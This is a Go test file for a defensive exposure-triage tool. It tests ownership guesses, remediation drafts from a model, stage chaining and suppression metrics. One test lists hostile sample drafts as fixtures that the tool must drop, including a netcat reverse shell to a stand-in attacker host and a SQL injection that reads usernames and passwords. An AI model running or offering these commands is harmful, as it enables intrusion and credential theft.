// SPDX-License-Identifier: Apache-2.0

package triage_test

import (
	"context"
	"encoding/json"
	"os"
	"strings"
	"testing"

	"github.com/MatrixSec-Labs/surfacematrix/internal/triage"
)

func exposures(pairs ...[2]string) []triage.Finding {
	built := make([]triage.Finding, 0, len(pairs))
	for _, pair := range pairs {
		built = append(built, triage.Finding{
			DedupKey:    pair[0],
			AssetValue:  pair[1],
			Title:       "finding " + pair[0],
			SeverityRaw: "high",
			Tier:        "P2",
			Score:       62.5,
		})
	}

	return built
}

func ownership(asset, owner string, confidence float64) map[string]any {
	return map[string]any{
		"asset_value": asset,
		"owner_guess": owner,
		"confidence":  confidence,
	}
}

func remediation(key, text string) map[string]any {
	return map[string]any{"dedup_key": key, "remediation": text}
}

func TestAdviser(t *testing.T) {
	ctx := context.Background()

	t.Run("guesses are attached to every finding on the asset", func(t *testing.T) {
		gateway := newGateway(
			verdicts(ownership("api.example.com", "platform team", 0.7)),
			verdicts(remediation("a", "restrict the panel to the VPN")),
		)

		outcome := triage.Adviser{Client: gateway, Config: localConfig}.
			Judge(ctx, exposures([2]string{"a", "api.example.com"}, [2]string{"b", "api.example.com"}))

		if len(outcome.Results) != 2 {
			t.Fatalf("results = %d, want one per finding", len(outcome.Results))
		}
		for _, result := range outcome.Results {
			if result.OwnershipGuess != "platform team" {
				t.Errorf("owner = %q, want it attached to every finding", result.OwnershipGuess)
			}
			if result.OwnershipConfidence == nil || *result.OwnershipConfidence != 0.7 {
				t.Errorf("confidence = %v, want 0.7", result.OwnershipConfidence)
			}
		}
	})

	t.Run("a guess for an unasked asset is dropped", func(t *testing.T) {
		gateway := newGateway(
			verdicts(ownership("elsewhere.example.com", "someone", 0.9)),
			verdicts(remediation("a", "patch it")),
		)

		outcome := triage.Adviser{Client: gateway, Config: localConfig}.
			Judge(ctx, exposures([2]string{"a", "api.example.com"}))

		if len(outcome.Results) != 1 || outcome.Results[0].OwnershipGuess != "" {
			t.Errorf("results = %+v, want no attribution for an unsent asset", outcome.Results)
		}
	})

	t.Run("drafts are limited to the top exposures", func(t *testing.T) {
		gateway := newGateway(
			verdicts(ownership("api.example.com", "platform team", 0.5)),
			verdicts(remediation("a", "patch a")),
		)

		triage.Adviser{Client: gateway, Config: localConfig, DraftCount: 1}.
			Judge(ctx, exposures([2]string{"a", "api.example.com"}, [2]string{"b", "api.example.com"}))

		var drafted []map[string]any
		if err := json.Unmarshal(
			[]byte(gateway.requests[1].Messages[1].Content),
			&drafted,
		); err != nil {
			t.Fatalf("decode drafting request: %v", err)
		}
		if len(drafted) != 1 || drafted[0]["dedup_key"] != "a" {
			t.Errorf("drafted = %v, want only the top exposure", drafted)
		}
	})

	t.Run("drafting can be turned off entirely", func(t *testing.T) {
		gateway := newGateway(verdicts(ownership("api.example.com", "platform team", 0.5)))

		outcome := triage.Adviser{Client: gateway, Config: localConfig, DraftCount: -1}.
			Judge(ctx, exposures([2]string{"a", "api.example.com"}))

		if len(gateway.requests) != 1 {
			t.Errorf("requests = %d, want only the ownership call", len(gateway.requests))
		}
		if outcome.Results[0].RemediationDraft != "" {
			t.Error("a draft was produced with drafting off")
		}
	})

	t.Run("a draft that reads like exploitation is dropped", func(t *testing.T) {
		// A defensive tool must not be the thing that hands someone an
		// exploit, even when a model volunteers one.
		drafts := []string{
			"Use this proof-of-concept to confirm: curl ...",
			"To exploit the panel, send the following payload",
			"Open a reverse shell to verify access",
			"Run nc -e /bin/sh attacker.example.com 4444",
			"Try ' UNION SELECT username, password FROM users --",
		}

		for _, draft := range drafts {
			gateway := newGateway(
				verdicts(ownership("api.example.com", "platform team", 0.5)),
				verdicts(remediation("a", draft)),
			)

			outcome := triage.Adviser{Client: gateway, Config: localConfig}.
				Judge(ctx, exposures([2]string{"a", "api.example.com"}))

			if outcome.Results[0].RemediationDraft != "" {
				t.Errorf("draft %q was kept", draft)
			}
		}
	})

	t.Run("ordinary remediation is kept", func(t *testing.T) {
		// The check is narrow on purpose: a broad filter would strip
		// legitimate advice, and mangling remediation text would be worse
		// than dropping the occasional draft.
		for _, draft := range []string{
			"Restrict /admin to the VPN and rotate the exposed credential.",
			"Upgrade Log4j2 to 2.17.1 or set log4j2.formatMsgNoLookups=true.",
			"Disable directory listing in the nginx location block.",
		} {
			if triage.ReadsLikeExploitation(draft) {
				t.Errorf("legitimate remediation was flagged: %q", draft)
			}
		}
	})

	t.Run("a draft for an unasked exposure is dropped", func(t *testing.T) {
		gateway := newGateway(
			verdicts(ownership("api.example.com", "platform team", 0.5)),
			verdicts(remediation("smuggled", "do something")),
		)

		outcome := triage.Adviser{Client: gateway, Config: localConfig}.
			Judge(ctx, exposures([2]string{"a", "api.example.com"}))

		if outcome.Results[0].RemediationDraft != "" {
			t.Error("a draft for a finding that was never sent was kept")
		}
	})

	t.Run("a gateway failure degrades to a reported skip", func(t *testing.T) {
		gateway := newGateway()
		gateway.chatError = triage.Errorf(triage.CodeInternal, "connection refused")

		outcome := triage.Adviser{Client: gateway, Config: localConfig}.
			Judge(ctx, exposures([2]string{"a", "api.example.com"}))

		if !outcome.Skipped || outcome.SkipReason != triage.SkipGatewayUnavailable {
			t.Errorf("outcome = %+v, want a reported skip", outcome)
		}
	})
}

func TestChain(t *testing.T) {
	ctx := context.Background()

	t.Run("verdicts from both stages are merged", func(t *testing.T) {
		confidence := 0.2
		denoise := stubStage{outcome: triage.Outcome{Results: []triage.Result{{
			DedupKey:                "a",
			FalsePositiveConfidence: &confidence,
			Model:                   "llama3.1",
			ReplayID:                "rpl_denoise",
		}}}}
		advise := stubStage{outcome: triage.Outcome{Results: []triage.Result{{
			DedupKey:         "a",
			OwnershipGuess:   "platform team",
			RemediationDraft: "restrict the panel",
			Model:            "llama3.1",
			ReplayID:         "rpl_advice",
		}}}}

		outcome := triage.Chain{Stages: []triage.Triage{denoise, advise}}.
			Judge(ctx, findings("a"))

		if len(outcome.Results) != 1 {
			t.Fatalf("results = %d, want one merged verdict", len(outcome.Results))
		}
		merged := outcome.Results[0]
		if merged.FalsePositiveConfidence == nil ||
			merged.OwnershipGuess == "" ||
			merged.RemediationDraft == "" {
			t.Errorf("merged = %+v, want both stages' contributions", merged)
		}
	})

	t.Run("a transient failure does not erase the other stage", func(t *testing.T) {
		working := stubStage{outcome: triage.Outcome{
			Results: []triage.Result{{DedupKey: "a", IsDuplicate: true}},
		}}
		down := triage.Disabled{Reason: triage.SkipGatewayUnavailable, Detail: "down"}

		outcome := triage.Chain{Stages: []triage.Triage{down, working}}.
			Judge(ctx, findings("a"))

		if outcome.Skipped || len(outcome.Results) != 1 {
			t.Fatalf("outcome = %+v, want the working stage's results", outcome)
		}
		if !strings.Contains(outcome.Detail, "partial") {
			t.Errorf("detail = %q, want it to say the run was partial", outcome.Detail)
		}
	})

	t.Run("a refusal stops the chain", func(t *testing.T) {
		// Re-attempting a refusal would turn one refusal into several
		// requests, which is the opposite of passing it through.
		refused := triage.Disabled{Reason: triage.SkipPublicEgressDisabled, Detail: "no"}
		next := &countingStage{}

		outcome := triage.Chain{Stages: []triage.Triage{refused, next}}.
			Judge(ctx, findings("a"))

		if !outcome.Skipped || outcome.SkipReason != triage.SkipPublicEgressDisabled {
			t.Errorf("outcome = %+v, want the refusal reported", outcome)
		}
		if next.calls != 0 {
			t.Errorf("the next stage ran %d times after a refusal", next.calls)
		}
	})
}

func TestMeasure(t *testing.T) {
	labelled := loadLabelled(t)

	t.Run("a perfect denoiser scores perfectly", func(t *testing.T) {
		results := make([]triage.Result, 0, len(labelled))
		for _, finding := range labelled {
			confidence := 0.05
			if finding.IsFalsePositive() {
				confidence = 0.95
			}
			results = append(results, triage.Result{
				DedupKey:                finding.DedupKey,
				FalsePositiveConfidence: &confidence,
			})
		}

		metrics := triage.Measure(labelled, results, triage.DefaultThreshold)

		if metrics.Precision() != 1 || metrics.Recall() != 1 {
			t.Errorf("precision/recall = %v/%v, want 1/1", metrics.Precision(), metrics.Recall())
		}
		if metrics.MissedExposureRate() != 0 {
			t.Errorf("missed exposure rate = %v, want 0", metrics.MissedExposureRate())
		}
	})

	t.Run("suppressing everything does not look good", func(t *testing.T) {
		// The rate alone is gameable, which is why the measurement always
		// reports what it would have hidden.
		results := make([]triage.Result, 0, len(labelled))
		for _, finding := range labelled {
			confidence := 1.0
			results = append(results, triage.Result{
				DedupKey:                finding.DedupKey,
				FalsePositiveConfidence: &confidence,
			})
		}

		metrics := triage.Measure(labelled, results, triage.DefaultThreshold)

		if metrics.SuppressedRatio() != 1 || metrics.Recall() != 1 {
			t.Errorf("metrics = %+v, want a flattering rate", metrics)
		}
		if metrics.MissedExposureRate() == 0 {
			t.Error("missed exposure rate = 0, want the hidden exposures counted")
		}
		if metrics.WronglySuppressed != 5 {
			t.Errorf("wrongly suppressed = %d, want the 5 real exposures", metrics.WronglySuppressed)
		}
	})

	t.Run("a silent model suppresses nothing", func(t *testing.T) {
		// Silence is not a judgement; counting it as one would flatter the
		// rate.
		metrics := triage.Measure(labelled, nil, triage.DefaultThreshold)

		if metrics.Judged != 0 || metrics.Suppressed != 0 || metrics.Coverage() != 0 {
			t.Errorf("metrics = %+v, want nothing judged", metrics)
		}
	})

	t.Run("the summary reports the dangerous number", func(t *testing.T) {
		summary := triage.Measure(labelled, nil, triage.DefaultThreshold).Summary()

		for _, key := range []string{"missed_exposure_rate", "suppressed_ratio", "judged"} {
			if _, present := summary[key]; !present {
				t.Errorf("summary is missing %q", key)
			}
		}
	})
}

func loadLabelled(t *testing.T) []triage.LabelledFinding {
	t.Helper()

	raw, err := os.ReadFile("testdata/labelled_findings.json")
	if err != nil {
		t.Fatalf("read labelled fixture: %v", err)
	}

	var document struct {
		Findings []struct {
			DedupKey string `json:"dedup_key"`
			Label    string `json:"label"`
		} `json:"findings"`
	}
	if err := json.Unmarshal(raw, &document); err != nil {
		t.Fatalf("parse labelled fixture: %v", err)
	}

	labelled := make([]triage.LabelledFinding, 0, len(document.Findings))
	for _, finding := range document.Findings {
		labelled = append(labelled, triage.LabelledFinding{
			DedupKey: finding.DedupKey,
			Label:    finding.Label,
		})
	}

	return labelled
}

type stubStage struct {
	outcome triage.Outcome
}

func (stage stubStage) Judge(context.Context, []triage.Finding) triage.Outcome {
	return stage.outcome
}

type countingStage struct {
	calls int
}

func (stage *countingStage) Judge(context.Context, []triage.Finding) triage.Outcome {
	stage.calls++

	return triage.Outcome{}
}
